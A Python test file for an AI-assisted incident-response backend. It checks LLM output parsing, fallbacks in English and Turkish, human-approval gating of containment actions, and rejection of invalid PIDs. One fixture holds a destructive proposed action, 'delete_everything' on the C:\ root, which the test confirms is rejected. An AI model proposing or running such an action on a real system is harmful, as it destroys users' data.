    )
    assert res_o.status_code == 200
    assert captured[1]["json"]["max_tokens"] >= 8192

    # Anthropic Claude Full Scan (autonomous_mode=False)
    res_c = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "claude",
            "api_key": "fake-claude-key",
            "language": "tr",
            "autonomous_mode": False,
            "full_scan_bundle": {"system_info": {"status": "ok"}},
        },
    )
    assert res_c.status_code == 200
    assert captured[2]["json"]["max_tokens"] >= 8192


def test_ai_analyze_fallback_on_truncated_json_bilingual_tr_and_en(monkeypatch):
    truncated_reply = '{"risk_score": 15, "risk_level": "Low", "executive_summary": "Yarım kesilmiş JSON'

    def handler(url: str, kwargs: Dict[str, Any]):
        return _DummyResponse(
            200,
            {"candidates": [{"content": {"parts": [{"text": truncated_reply}]}}]},
        )

    _patch_httpx_post(monkeypatch, handler)

    # Turkish fallback
    res_tr = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "gemini",
            "api_key": "fake-gemini-key",
            "language": "tr",
            "autonomous_mode": False,
            "triage_payload": {},
        },
    )
    assert res_tr.status_code == 200
    parsed_tr = AIAnalyzeResponse.model_validate(res_tr.json())
    assert parsed_tr.risk_score == 0
    assert parsed_tr.risk_level == "Medium"
    assert "Yapay zekâ sağlayıcısı geçerli bir JSON yanıtı döndürmedi" in parsed_tr.executive_summary
    assert parsed_tr.key_findings[0].title == "Yapılandırılmamış Yapay Zekâ Yanıtı"
    assert "Model katı JSON şemasına uymadı" in parsed_tr.key_findings[0].explanation
    assert parsed_tr.remediation_steps[0].action == (
        "AI triyaj analizini tekrar çalıştırın veya JSON destekli bir modele geçin."
    )

    # English fallback remains 100% backward-compatible
    res_en = client.post(
        "/api/v1/ai/analyze",
        json={
            "provider": "gemini",
            "api_key": "fake-gemini-key",
            "language": "en",
            "autonomous_mode": False,
            "triage_payload": {},
        },
    )
    assert res_en.status_code == 200
    parsed_en = AIAnalyzeResponse.model_validate(res_en.json())
    assert parsed_en.risk_score == 0
    assert parsed_en.risk_level == "Medium"
    assert "The AI provider returned a non-JSON response." in parsed_en.executive_summary
    assert parsed_en.key_findings[0].title == "Unstructured AI Response"
    assert "The model did not follow the strict JSON schema" in parsed_en.key_findings[0].explanation
    assert parsed_en.remediation_steps[0].action == (
        "Re-run the AI triage analysis or switch to a JSON-capable model."
    )


def test_extract_dfir_actions_from_fenced_json_single_and_array_and_dedupe():
    raw_single = (
        "Stop the suspicious service via the approval card below.\n\n"
        "```json\n"
        '{"action_type": "stop_service", "title": "Stop AnyDesk Service", "reason": "Unauthorized RMM", "risk_level": "High", "params": {"service_name": "AnyDesk"}}\n'
        "```"
    )
    cleaned_single, actions_single = ai_analyst._extract_dfir_actions(raw_single)
    assert "```json" not in cleaned_single
    assert "Stop the suspicious service" in cleaned_single
    assert len(actions_single) == 1
    assert actions_single[0].action_type == "stop_service"
    assert actions_single[0].params == {"service_name": "AnyDesk"}
    assert actions_single[0].action_id.startswith("act-")

    raw_array = (
        "Multiple containment actions recommended:\n\n"
        "```json\n"
        "[\n"
        '  {"action_id": "act-dup", "action_type": "kill_process", "title": "Kill beacon", "reason": "C2", "risk_level": "High", "params": {"pid": 4412, "process_name": "beacon.exe"}},\n'
        '  {"action_id": "act-dup", "action_type": "kill_process", "title": "Kill beacon duplicate", "reason": "C2", "risk_level": "High", "params": {"pid": 4412, "process_name": "beacon.exe"}},\n'
        '  {"action_id": "act-2", "action_type": "block_ip_firewall", "title": "Block C2 IP", "reason": "Outbound C2", "risk_level": "High", "params": {"ip": "203.0.113.55", "direction": "out"}}\n'
        "]\n"
        "```"
    )
    cleaned_arr, actions_arr = ai_analyst._extract_dfir_actions(raw_array)
    assert "```json" not in cleaned_arr
    assert "Multiple containment actions recommended:" in cleaned_arr
    assert len(actions_arr) == 2
    assert [a.action_id for a in actions_arr] == ["act-dup", "act-2"]
    assert [a.action_type for a in actions_arr] == ["kill_process", "block_ip_firewall"]


def test_extract_dfir_actions_preserves_non_action_and_empty_params_json_blocks():
    raw_text = (
        "Here is sample telemetry:\n\n"
        "```json\n"
        '{"hostname": "SOC-HOST-01", "pid": 4412, "remote_ip": "198.51.100.10"}\n'
        "```\n\n"
        "And an unallowlisted or empty-params snippet:\n\n"
        "```json\n"
        '{"action_type": "delete_everything", "params": {"path": "C:\\\\"}}\n'
        "```\n\n"
        "```json\n"
        '{"action_type": "kill_process", "params": {}}\n'
        "```"
    )
    cleaned, actions = ai_analyst._extract_dfir_actions(raw_text)
    assert actions == []
    assert "SOC-HOST-01" in cleaned
    assert "delete_everything" in cleaned
    assert '"params": {}' in cleaned


def test_ai_chat_extracts_fenced_json_actions_and_prompt_has_anti_hallucination_guardrail(monkeypatch):
    # Verify anti-hallucination guardrail is present in DFIR_CHAT_SYSTEM_PROMPT
    prompt_low = ai_analyst.DFIR_CHAT_SYSTEM_PROMPT.lower()
    assert "never fabricate" in prompt_low
    assert "chat text cannot execute" in prompt_low
    assert "approve & execute" in prompt_low

    llm_reply = (
        "Please click Approve & Execute on the card below to disable the task.\n\n"
        "```json\n"
        '{"action_type": "disable_scheduled_task", "title": "Disable EvilTask", "reason": "Suspicious persistence", "params": {"task_name": "\\\\EvilTask"}}\n'
        "```"
    )

    def handler(url: str, kwargs: Dict[str, Any]):
        return _DummyResponse(
            200,
            {"candidates": [{"content": {"parts": [{"text": llm_reply}]}}]},
        )

    _patch_httpx_post(monkeypatch, handler)

    res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "gemini",
            "api_key": "fake-gemini-key",
            "message": "Disable EvilTask",
            "autonomous_mode": False,
        },
    )
    assert res.status_code == 200
    parsed = AIChatResponse.model_validate(res.json())
    assert "```json" not in parsed.reply
    assert len(parsed.proposed_actions) == 1
    assert parsed.proposed_actions[0].action_type == "disable_scheduled_task"
    assert parsed.proposed_actions[0].params == {"task_name": r"\EvilTask"}


def test_parse_analysis_json_preserves_valid_json_with_escaped_windows_paths(monkeypatch):
    def _must_not_run(candidate: str) -> str:
        raise AssertionError("Fallback sanitizer must not run on already-valid JSON")

    monkeypatch.setattr(ai_analyst, "_sanitize_malformed_json", _must_not_run)

    valid_payload = {
        "risk_score": 15,
        "risk_level": "Low",
        "executive_summary": r"Verified C:\Windows\System32\hosts is clean with no active threats.",
        "key_findings": [
            {
                "title": "[System] Clean Hosts File",
                "severity": "Low",
                "explanation": r"Checked C:\Windows\System32\hosts\nLine 2\tOK.",
                "mitre_techniques": [],
            }
        ],
        "remediation_steps": [
            {
                "action": r"Keep monitoring C:\Windows\System32\hosts",
                "command_hint": None,
            }
        ],
    }
    raw_json = json.dumps(valid_payload)
    assert r"C:\\Windows\\System32\\hosts" in raw_json

    result = ai_analyst._parse_analysis_json(raw_json, "gemini", "gemini-2.5-flash", language="en")
    assert result.risk_score == 15
    assert result.risk_level == "Low"
    assert r"C:\Windows\System32\hosts" in result.executive_summary
    assert len(result.key_findings) == 1
    assert result.key_findings[0].explanation == r"Checked C:\Windows\System32\hosts\nLine 2\tOK."
    assert result.remediation_steps[0].action == r"Keep monitoring C:\Windows\System32\hosts"


def test_parse_analysis_json_recovers_unescaped_windows_paths_and_trailing_commas():
    malformed_raw = (
        "```json\n"
        "{\n"
        '  "risk_score": 32,\n'
        '  "risk_level": "Low",\n'
        '  "executive_summary": "Inspected C:\\Windows\\System32\\hosts and C:\\Program Files\\App\\app.exe.\\nUnicode ok: \\u0041.",\n'
        '  "key_findings": [\n'
        "    {\n"
        '      "title": "[Event Logs] Hosts File Check",\n'
        '      "severity": "Low",\n'
        '      "explanation": "Alert referenced C:\\Windows\\System32\\hosts and already-escaped C:\\\\Windows\\\\System32\\\\drivers\\\\etc\\\\hosts.",\n'
        '      "mitre_techniques": ["T1565.001",],\n'
        "    },\n"
        "  ],\n"
        '  "remediation_steps": [\n'
        "    {\n"
        '      "action": "No containment required; continue baseline monitoring.",\n'
        '      "command_hint": null,\n'
        "    },\n"
        "  ],\n"
        "}\n"
        "```"
    )

    result = ai_analyst._parse_analysis_json(malformed_raw, "gemini", "gemini-2.5-flash", language="en")
    assert result.risk_score == 32
    assert result.risk_level == "Low"
    assert r"C:\Windows\System32\hosts" in result.executive_summary
    assert r"C:\Program Files\App\app.exe" in result.executive_summary
    assert "\nUnicode ok: A." in result.executive_summary
    assert len(result.key_findings) == 1
    assert r"C:\Windows\System32\hosts" in result.key_findings[0].explanation
    assert r"C:\Windows\System32\drivers\etc\hosts" in result.key_findings[0].explanation
    assert result.key_findings[0].mitre_techniques == ["T1565.001"]
    assert len(result.remediation_steps) == 1


def test_parse_analysis_json_non_json_prose_triggers_en_tr_fallback_and_logs_error_only(caplog):
    prose = "The host looks mostly clean. SECRET_TELEMETRY_MARKER_XYZ should never be logged."

    with caplog.at_level("WARNING", logger=ai_analyst.logger.name):
        res_en = ai_analyst._parse_analysis_json(prose, "gemini", "gemini-2.5-flash", language="en")
        res_tr = ai_analyst._parse_analysis_json(prose, "gemini", "gemini-2.5-flash", language="tr")

    assert res_en.risk_score == 0
    assert res_en.risk_level == "Medium"
    assert res_en.key_findings[0].title == "Unstructured AI Response"
    assert "non-JSON response" in res_en.executive_summary

    assert res_tr.risk_score == 0
    assert res_tr.risk_level == "Medium"
    assert res_tr.key_findings[0].title == "Yapılandırılmamış Yapay Zekâ Yanıtı"
    assert "geçerli bir JSON yanıtı döndürmedi" in res_tr.executive_summary

    assert len(caplog.records) == 2
    for rec in caplog.records:
        msg = rec.getMessage()
        assert "line " in msg and "col " in msg
        assert "SECRET_TELEMETRY_MARKER_XYZ" not in msg


def test_gemini_full_scan_requests_use_8192_tokens_and_never_collide_tools_with_response_mime_type(monkeypatch):
    valid_json = json.dumps(
        {
            "risk_score": 10,
            "risk_level": "Low",
            "executive_summary": "Clean baseline.",
            "key_findings": [],
            "remediation_steps": [],
        }
    )

    def handler(url: str, kwargs: Dict[str, Any]):
        return _DummyResponse(
            200,
            {"candidates": [{"content": {"parts": [{"text": valid_json}]}}]},
        )

    captured = _patch_httpx_post(monkeypatch, handler)
    monkeypatch.setattr(
        ai_analyst,
        "_run_deterministic_kev_audit",
        lambda: {"status": "offline", "matches": [], "total_matched_products": 0, "exploited_count": 0},
    )

    for autonomous in (True, False):
        ai_analyst.analyze_triage_data(
            provider="gemini",
            api_key="fake-gemini-key",
            model="gemini-2.5-flash",
            triage_payload={},
            language="en",
            autonomous_mode=autonomous,
            full_scan_bundle={"system_info": {"os_info": {"hostname": "TEST-HOST"}}},
        )

    assert len(captured) == 2
    for req in captured:
        body = req["json"]
        gen_cfg = body.get("generationConfig") or {}
        assert gen_cfg.get("maxOutputTokens") == 8192
        # Guardrail: never combine Gemini `tools` with `responseMimeType: "application/json"`
        if "tools" in body:
            assert gen_cfg.get("responseMimeType") != "application/json"
        assert gen_cfg.get("responseMimeType") is None


def test_chat_system_prompt_has_anti_hallucination_and_proactive_action_delivery_rules():
    prompt = ai_analyst.DFIR_CHAT_SYSTEM_PROMPT
    prompt_low = prompt.lower()

    # 1. Anti-hallucination guardrail remains intact
    assert "never fabricate" in prompt_low
    assert "chat text cannot execute host actions" in prompt_low
    assert "approve & execute" in prompt_low

    # 2. Proactive action-delivery rule prevents dead-end refusals
    assert "proactive action-delivery rule" in prompt_low
    assert "immediately in the same response" in prompt_low
    assert "dfir_actions" in prompt
    assert "```powershell" in prompt
    assert "**apply**" in prompt_low
    assert "let me know if you want me to generate the script" in prompt_low


def test_chat_system_prompt_conditionally_gates_tool_instructions(monkeypatch):
    # Condition A: When tools are NOT attached, base/built prompt must NOT mention internal tool names
    no_tools_prompt = ai_analyst.build_chat_system_prompt(tools_attached=False)
    for internal_tool in (
        "inspect_live_processes_and_services",
        "inspect_hosts_file",
        "inspect_browser_history",
        "inspect_browser_extensions",
        "inspect_dns_cache",
        "query_event_logs",
        "inspect_lsass_and_edr_integrity",
        "inspect_super_timeline",
    ):
        assert internal_tool not in ai_analyst.DFIR_CHAT_SYSTEM_PROMPT
        assert internal_tool not in no_tools_prompt
    assert "no automated host-inspection tools are attached" in no_tools_prompt.lower()
    assert "```powershell" in no_tools_prompt
    assert "dfir_actions" in no_tools_prompt

    # Condition B: When tools ARE attached, prompt forbids inventing tools or writing fake "calling tool..." text
    with_tools_prompt = ai_analyst.build_chat_system_prompt(tools_attached=True)
    with_tools_low = with_tools_prompt.lower()
    assert "never invent nonexistent tool names" in with_tools_low
    assert "calling tool" in with_tools_low
    assert "never fabricate tool output" in with_tools_low
    assert "```powershell" in with_tools_prompt

    # Verify all 3 providers receive the proper conditionally gated prompt in chat_with_analyst
    for provider in ("gemini", "openai", "claude"):
        captured_no_tools: List[str] = []

        def fake_call_no_tools(
            provider,
            api_key,
            model,
            system_prompt,
            messages,
            max_tokens=2048,
            temperature=0.2,
        ):
            captured_no_tools.append(system_prompt)
            return "Here is a ready-to-click PowerShell check."

        monkeypatch.setattr(ai_analyst, "_call_provider", fake_call_no_tools)
        ai_analyst.chat_with_analyst(
            provider=provider,
            api_key="test-key",
            model=None,
            message="Check the hosts file",
            autonomous_mode=False,
        )
        assert len(captured_no_tools) == 1
        sent = captured_no_tools[0]
        assert "inspect_hosts_file" not in sent
        assert "inspect_live_processes_and_services" not in sent
        assert "inspect_browser_history" not in sent
        assert "chat text cannot execute host actions" in sent.lower()
        assert "proactive action-delivery rule" in sent.lower()
        assert "approve & execute" in sent.lower()
        assert "**apply**" in sent.lower()


def test_live_check_tool_exposed_across_all_providers_and_chat_prompt_rules(monkeypatch):
    from backend.modules import agent_tools

    # 1. Verify AUTONOMOUS_TOOL_PROTOCOL exposes inspect_live_processes_and_services to all providers
    assert "inspect_live_processes_and_services" in ai_analyst.AUTONOMOUS_TOOL_PROTOCOL
    assert "inspect_live_processes_and_services" in agent_tools.READ_ONLY_TOOL_REGISTRY

    # 2. Verify all supported providers (gemini, openai, claude) receive the shared prompt/tool protocol
    #    and can invoke inspect_live_processes_and_services in autonomous chat mode
    monkeypatch.setattr(
        agent_tools,
        "inspect_live_processes_and_services",
        lambda query="": {
            "query": query,
            "processes": [
                {
                    "pid": 22310,
                    "name": "AnyDesk.exe",
                    "exe": r"C:\Users\<REDACTED>\AppData\Local\AnyDesk\AnyDesk.exe",
                    "status": "running",
                }
            ],
            "services": [
                {
                    "name": "AnyDesk",
                    "display_name": "AnyDesk Service",
                    "status": "running",
                    "start_type": "automatic",
                }
            ],
            "total_matching_processes": 1,
            "total_matching_services": 1,
        },
    )

    for provider in ("gemini", "openai", "claude"):
        captured_prompts = []
        call_count = {"n": 0}

        def fake_call_provider(
            provider,
            api_key,
            model,
            system_prompt,
            messages,
            max_tokens=2048,
            temperature=0.2,
        ):
            captured_prompts.append(system_prompt)
            call_count["n"] += 1
            if call_count["n"] == 1:
                return '{"tool_call": {"name": "inspect_live_processes_and_services", "arguments": {"query": "anydesk"}}}'
            return "AnyDesk is currently running (PID 22310, Service Name: AnyDesk)."

        monkeypatch.setattr(ai_analyst, "_call_provider", fake_call_provider)
        resp = ai_analyst.chat_with_analyst(
            provider=provider,
            api_key="test-key",
            model=None,
            message="Is AnyDesk running right now?",
            autonomous_mode=True,
        )
        assert resp.provider == provider
        assert len(resp.tool_trace) == 1
        assert resp.tool_trace[0].tool_name == "inspect_live_processes_and_services"
        assert resp.tool_trace[0].status == "ok"
        assert "1 processes, 1 services" in resp.tool_trace[0].summary
        assert "inspect_live_processes_and_services" in captured_prompts[0]
        assert "never invent nonexistent tool names" in captured_prompts[0].lower()


def test_build_live_host_snapshot_grouped_services_access_denied_and_stopped_netmon(monkeypatch):
    import psutil
    import backend.main as main_mod

    class FakeProc:
        def __init__(self, pid, name, status="running", deny=False):
            self._deny = deny
            self._info = {"pid": pid, "name": name, "status": status}

        @property
        def info(self):
            if self._deny:
                raise psutil.AccessDenied(pid=self._info["pid"])
            return self._info

    class FakeService:
        def __init__(self, name, display_name, status="running", start_type="automatic", deny=False):
            self._name = name
            self._display_name = display_name
            self._status = status
            self._start_type = start_type
            self._deny = deny

        def name(self):
            if self._deny:
                raise psutil.AccessDenied()
            return self._name

        def display_name(self):
            return self._display_name

        def status(self):
            return self._status

        def start_type(self):
            return self._start_type

    monkeypatch.setattr(
        main_mod.psutil,
        "process_iter",
        lambda attrs=None: [
            FakeProc(19524, "AnyDesk.exe"),
            FakeProc(7468, "AnyDesk.exe"),
            FakeProc(9999, "SecretProc.exe", deny=True),
            FakeProc(400, "explorer.exe"),
        ],
    )
    monkeypatch.setattr(
        main_mod.psutil,
        "win_service_iter",
        lambda: [
            FakeService("DeniedSvc", "Denied Service", deny=True),
            FakeService("AnyDesk", "AnyDesk Service", status="stopped", start_type="manual"),
            FakeService("WinDefend", "Windows Defender Antivirus", status="running", start_type="automatic"),
        ],
        raising=False,
    )

    def fail_net_connections(*args, **kwargs):
        raise AssertionError("psutil.net_connections MUST NOT be called when Network Monitor is stopped")

    monkeypatch.setattr(main_mod.psutil, "net_connections", fail_net_connections, raising=False)

    # Ensure network monitor is stopped with 1 cached record
    monkeypatch.setattr(main_mod.network_monitor_service._active_event, "is_set", lambda: False)
    fake_records = {
        ("AnyDesk.exe", 7468, "TCP", "198.51.100.10", 443): {
            "process_name": "AnyDesk.exe",
            "pid": 7468,
            "protocol": "TCP",
            "remote_ip": "198.51.100.10",
            "remote_port": 443,
            "domain": "relay.anydesk.com",
            "status": "ESTABLISHED",
            "is_external": True,
            "last_seen": "2026-11-27T11:00:00+00:00",
            "_last_seen_ts": 1000.0,
        }
    }
    monkeypatch.setattr(main_mod.network_monitor_service, "_records", fake_records)

    with main_mod._FRESHNESS_LOCK:
        main_mod._MODULE_FRESHNESS.clear()
        main_mod._MODULE_FRESHNESS["event_logs"] = "2026-11-27T10:00:00+00:00"

    snap = main_mod._build_live_host_snapshot("Check AnyDesk status right now")
    assert snap["snapshot_time"]
    assert snap["total_process_count"] == 3
    # AnyDesk.exe prioritized first and grouped with sorted PIDs
    assert snap["running_processes"][0] == {"name": "AnyDesk.exe", "pids": [7468, 19524]}
    # Matching service prioritized first with both name and display_name
    assert snap["services"][0]["name"] == "AnyDesk"
    assert snap["services"][0]["display_name"] == "AnyDesk Service"
    assert any(s["name"] == "WinDefend" for s in snap["services"])
    # Hidden freshness metadata included
    assert snap["module_freshness"]["event_logs"] == "2026-11-27T10:00:00+00:00"
    # Stopped Network Monitor MUST have empty live_connections
    assert snap["network_monitor"]["status"] == "stopped"
    assert snap["network_monitor"]["cached_connections_count"] == 1
    assert snap["network_monitor"]["live_connections"] == []

    # When running, live_connections IS populated
    monkeypatch.setattr(main_mod.network_monitor_service._active_event, "is_set", lambda: True)
    snap_running = main_mod._build_live_host_snapshot("Check network")
    assert snap_running["network_monitor"]["status"] == "running"
    assert len(snap_running["network_monitor"]["live_connections"]) == 1
    assert snap_running["network_monitor"]["live_connections"][0]["remote_ip"] == "198.51.100.10"


def test_hitl_start_network_monitor_idempotent_and_requires_approval(monkeypatch):
    from fastapi.testclient import TestClient
    import backend.main as main_mod
    from backend.schemas import NetworkMonitorResponse

    client = TestClient(main_mod.app)
    state = {"capturing": False, "start_calls": 0}

    monkeypatch.setattr(
        main_mod.network_monitor_service._active_event,
        "is_set",
        lambda: state["capturing"],
    )

    def fake_start_capture(auto_stop_seconds=None):
        state["start_calls"] += 1
        state["capturing"] = True
        return NetworkMonitorResponse(
            is_capturing=True,
            total_records=2,
            unique_external_ips=1,
            unique_processes=1,
            records=[],
            listening_ports=[],
        )

    monkeypatch.setattr(main_mod.network_monitor_service, "start_capture", fake_start_capture)

    with main_mod._FRESHNESS_LOCK:
        main_mod._MODULE_FRESHNESS.clear()
        main_mod._REFRESHED_MODULE_CACHE.clear()

    # Unapproved must be rejected
    r_unapproved = client.post(
        "/api/v1/ai/execute-approved-action",
        json={"action_type": "start_network_monitor", "target": "network_monitor", "approved": False},
    )
    assert r_unapproved.status_code == 400

    # First approved call starts monitor
    r1 = client.post(
        "/api/v1/ai/execute-approved-action",
        json={"action_type": "start_network_monitor", "target": "network_monitor", "approved": True},
    )
    assert r1.status_code == 200
    d1 = r1.json()
    assert d1["success"] is True
    assert d1["status"] == "running"
    assert d1["already_running"] is False
    assert "network_monitor" in main_mod._MODULE_FRESHNESS

    # Second approved call is idempotent
    r2 = client.post(
        "/api/v1/ai/execute-approved-action",
        json={"action_type": "start_network_monitor", "target": "network_monitor", "approved": True},
    )
    assert r2.status_code == 200
    d2 = r2.json()
    assert d2["success"] is True
    assert d2["status"] == "running"
    assert d2["already_running"] is True

    with main_mod._FRESHNESS_LOCK:
        main_mod._REFRESHED_MODULE_CACHE.clear()


def test_hitl_refresh_module_updates_cache_merges_chat_and_rejects_unknown(monkeypatch):
    from fastapi.testclient import TestClient
    import backend.main as main_mod

    client = TestClient(main_mod.app)

    with main_mod._FRESHNESS_LOCK:
        main_mod._MODULE_FRESHNESS.clear()
        main_mod._REFRESHED_MODULE_CACHE.clear()

    # Unknown module rejected with HTTP 400
    r_bad = client.post(
        "/api/v1/ai/execute-approved-action",
        json={"action_type": "refresh_module", "target": "drop_tables_evil", "approved": True},
    )
    assert r_bad.status_code == 400

    # Mock single-module collector (event_logs)
    fresh_event_payload = {
        "hours_scanned": 72,
        "total_events": 1,
        "critical_count": 1,
        "high_count": 0,
        "log_cleared_count": 0,
        "new_service_count": 1,
        "failed_logon_count": 0,
        "rdp_logon_count": 0,
        "suspicious_ps_count": 0,
        "security_log_restricted": False,
        "events": [
            {
                "timestamp": "2026-11-27T12:00:00Z",
                "event_id": 7045,
                "log_name": "System",
                "category": "New Service",
                "severity": "Critical",
                "summary": "FRESH_SERVICE_7045_MARKER",
                "details": "Freshly installed service",
                "username": "",
                "source_ip": "",
                "mitre_techniques": ["T1543.003"],
            }
        ],
    }

    class FakeEventResult:
        def model_dump(self):
            return fresh_event_payload

    monkeypatch.setattr(main_mod, "collect_event_logs", lambda hours=72: FakeEventResult())

    r_ok = client.post(
        "/api/v1/ai/execute-approved-action",
        json={"action_type": "refresh_module", "target": {"module": "event_logs"}, "approved": True},
    )
    assert r_ok.status_code == 200
    body = r_ok.json()
    assert body["success"] is True
    assert body["module"] == "event_logs"
    assert body["item_count"] == 1
    assert "event_logs" in main_mod._MODULE_FRESHNESS
    assert "event_logs" in main_mod._REFRESHED_MODULE_CACHE

    # Verify /api/v1/ai/chat merges fresher cached event_logs over stale client baseline
    captured_ctx = {}
    captured_snapshot = {}

    def fake_chat_with_analyst(**kwargs):
        captured_ctx.update(kwargs.get("triage_context") or {})
        captured_snapshot.update(kwargs.get("live_host_snapshot") or {})
        return ai_analyst.AIChatResponse(
            reply="Checked fresh event logs.",
            provider=kwargs["provider"],
            model="test-model",
        )

    monkeypatch.setattr(main_mod, "chat_with_analyst", fake_chat_with_analyst)
    monkeypatch.setattr(
        main_mod,
        "_build_live_host_snapshot",
        lambda user_message="": {
            "snapshot_time": "2026-11-27T12:01:00+00:00",
            "running_processes": [],
            "total_process_count": 0,
            "services": [],
            "network_monitor": {"status": "stopped", "cached_connections_count": 0, "last_updated": None, "live_connections": []},
            "module_freshness": dict(main_mod._MODULE_FRESHNESS),
        },
    )

    chat_res = client.post(
        "/api/v1/ai/chat",
        json={
            "provider": "gemini",
            "api_key": "fake-key",
            "message": "Any new services?",
            "triage_context": {
                "event_logs": {
                    "total_events": 0,
                    "events": [],
                }
            },
            "autonomous_mode": False,
        },
    )
    assert chat_res.status_code == 200
    assert captured_ctx["event_logs"]["events"][0]["summary"] == "FRESH_SERVICE_7045_MARKER"
    assert "event_logs" in captured_snapshot["module_freshness"]

    with main_mod._FRESHNESS_LOCK:
        main_mod._REFRESHED_MODULE_CACHE.clear()


def test_shared_chat_prompt_includes_live_snapshot_authority_across_all_providers(monkeypatch):
    live_snap = {
        "snapshot_time": "2026-11-27T12:05:00+00:00",
        "running_processes": [{"name": "explorer.exe", "pids": [400]}],
        "total_process_count": 1,
        "services": [{"name": "WinDefend", "display_name": "Windows Defender", "status": "running", "start_type": "automatic"}],
        "network_monitor": {"status": "stopped", "cached_connections_count": 0, "last_updated": None, "live_connections": []},
        "module_freshness": {"event_logs": "2026-11-27T09:00:00+00:00"},
    }

    for provider in ("gemini", "openai", "claude"):
        captured_prompts = []

        def fake_call_provider(
            provider,
            api_key,
            model,
            system_prompt,
            messages,
            max_tokens=1536,
            temperature=0.2,
        ):
            captured_prompts.append(system_prompt)
            return (
                "The Network Monitor is currently stopped. Would you like to start it?\n"
                "```dfir_actions\n"
                '[{"action_id": "act-net-1", "action_type": "start_network_monitor", '
                '"title": "Start Network Monitor", "reason": "Capture live connections", '
                '"risk_level": "Medium", "params": {}}]\n'
                "```"
            )

        monkeypatch.setattr(ai_analyst, "_call_provider", fake_call_provider)
        resp = ai_analyst.chat_with_analyst(
            provider=provider,
            api_key="test-key",
            model=None,
            message="Show me live network connections right now",
            autonomous_mode=False,
            live_host_snapshot=live_snap,
        )
        assert resp.provider == provider
        assert len(captured_prompts) == 1
        prompt = captured_prompts[0]
        assert "[LIVE HOST SNAPSHOT]" in prompt
        assert "module_freshness" in prompt
        assert "start_network_monitor" in prompt
        assert "refresh_module" in prompt
        assert "Live Authority" in prompt
        assert "Silent Freshness Protocol" in prompt
        assert len(resp.proposed_actions) == 1
        assert resp.proposed_actions[0].action_type == "start_network_monitor"


def test_is_valid_terminable_pid_validation_rules():
    for invalid in (None, True, False, 0, "0", 1, 2, 3, 4, "4", -1, -5, "-5", "abc", "", "   ", 4.5, "4.5", "1_000"):
        assert ai_analyst._is_valid_terminable_pid(invalid) is False, f"Expected False for {invalid!r}"

    for valid in (5, "5", 4896, "4896", " 4896 ", "+4896"):
        assert ai_analyst._is_valid_terminable_pid(valid) is True, f"Expected True for {valid!r}"


def test_proposed_process_termination_cards_filter_invalid_pids_and_preserve_valid_actions(monkeypatch):
    bad_actions = [
        {"action_id": "bad-0", "action_type": "kill_process", "title": "Kill 0", "reason": "Stopped", "risk_level": "High", "params": {"pid": 0, "process_name": "stopped.exe"}},
        {"action_id": "bad-str-0", "action_type": "kill_process", "title": "Kill str 0", "reason": "Stopped", "risk_level": "High", "params": {"pid": "0", "process_name": "stopped.exe"}},
        {"action_id": "bad-4", "action_type": "terminate_process", "title": "Kill System", "reason": "Protected", "risk_level": "High", "params": {"pid": 4, "process_name": "System"}},
        {"action_id": "bad-neg", "action_type": "kill_process", "title": "Kill neg", "reason": "Invalid", "risk_level": "High", "params": {"pid": -5}},
        {"action_id": "bad-none", "action_type": "terminate_process", "title": "Kill none", "reason": "Missing", "risk_level": "High", "params": {"pid": None}},
        {"action_id": "bad-bool", "action_type": "kill_process", "title": "Kill bool", "reason": "Bool", "risk_level": "High", "params": {"pid": True}},
        {"action_id": "bad-str", "action_type": "terminate_process", "title": "Kill str", "reason": "Non-int", "risk_level": "High", "params": {"pid": "abc"}},
        {"action_id": "bad-missing", "action_type": "kill_process", "title": "Kill missing", "reason": "No pid", "risk_level": "High", "params": {"process_name": "ghost.exe"}},
        {"action_id": "bad-top-0", "action_type": "terminate_process", "title": "Kill top 0", "reason": "Top-level 0", "risk_level": "High", "pid": 0, "params": {}},
    ]
    good_actions = [
        {"action_id": "ok-kill", "action_type": "kill_process", "title": "Kill evil", "reason": "Active C2", "risk_level": "High", "params": {"pid": 4896, "process_name": "evil.exe"}},
        {"action_id": "ok-term", "action_type": "terminate_process", "title": "Terminate evil2", "reason": "Active C2", "risk_level": "High", "params": {"pid": "5120", "process_name": "evil2.exe"}},
        {"action_id": "ok-svc", "action_type": "stop_service", "title": "Stop AnyDesk", "reason": "Unauthorized RMM", "risk_level": "Medium", "params": {"service_name": "AnyDesk"}},
        {"action_id": "ok-net", "action_type": "start_network_monitor", "title": "Start Network Monitor", "reason": "Live capture", "risk_level": "Medium", "params": {}},
    ]

    llm_reply = (
        "Recommended containment actions:\n"
        "```dfir_actions\n"
        f"{json.dumps(bad_actions + good_actions)}\n"
        "```"
    )

    for provider in ("gemini", "openai", "claude"):
        monkeypatch.setattr(ai_analyst, "_call_provider", lambda *args, **kwargs: llm_reply)
        resp = ai_analyst.chat_with_analyst(
            provider=provider,
            api_key="test-key",
            model=None,
            message="Propose containment actions",
            autonomous_mode=False,
        )
        assert [a.action_id for a in resp.proposed_actions] == [
            "ok-kill",
            "ok-term",
            "ok-svc",
            "ok-net",
        ], f"Unexpected actions for provider {provider}: {resp.proposed_actions}"
        assert resp.proposed_actions[0].params["pid"] == 4896
        assert resp.proposed_actions[1].params["pid"] == "5120"


def test_execute_approved_action_rejects_invalid_and_protected_pids_without_calling_psutil(monkeypatch):
    from backend.modules import agent_tools

    def _forbidden_psutil_process(*args, **kwargs):
        raise AssertionError("psutil.Process must NEVER be called for invalid or protected PIDs")

    monkeypatch.setattr(agent_tools.psutil, "Process", _forbidden_psutil_process)

    for action_type in ("terminate_process", "kill_process"):
        for bad_target in (0, "0", 4, "4", 1, -5, None, True, False, "abc", {"pid": 0}, {"pid": 4}):
            resp = client.post(
                "/api/v1/ai/execute-approved-action",
                json={
                    "action_type": action_type,
                    "target": bad_target,
                    "approved": True,
                },
            )
            assert resp.status_code == 400, (
                f"Expected HTTP 400 for action={action_type!r}, target={bad_target!r}, got {resp.status_code}"
            )
            detail = str(resp.json().get("detail") or "").lower()
            assert "pid" in detail







